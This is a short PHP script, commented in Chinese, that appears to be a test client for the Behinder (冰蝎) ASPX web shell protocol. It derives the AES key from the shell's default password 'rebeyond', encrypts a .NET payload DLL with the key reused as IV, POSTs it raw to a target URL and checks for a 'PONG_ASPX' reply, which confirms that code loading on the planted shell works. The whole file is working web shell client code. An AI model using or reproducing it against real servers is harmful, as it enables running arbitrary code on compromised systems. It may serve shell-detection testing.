<?php
// 冰蝎 ASPX 协议 Pong 测试客户端：
// body = RijndaelManaged CBC(IV=key) 加密的 payload DLL 字节（无 base64，raw POST）
// key = md5(pass)[0:16]，与 360 轮 s8/s9 shell 约定一致
if ($argc < 3) { fwrite(STDERR, "用法: php aspx_pong.php <url> <dll路径>\n"); exit(1); }
list(, $url, $dllPath) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$cls = file_get_contents($dllPath);
$enc = openssl_encrypt($cls, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $key); // IV=key, PKCS7 默认填充
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => "Content-Type: application/octet-stream\r\n",
    "content" => $enc,
    "timeout" => 20,
)));
$resp = @file_get_contents($url, false, $ctx);
echo "resp=" . var_export($resp, true) . "\n";
echo (strpos((string)$resp, "PONG_ASPX") !== false) ? "[PASS] ASPX 协议链路通（Assembly.Load→CreateInstance→Equals）\n" : "[FAIL]\n";
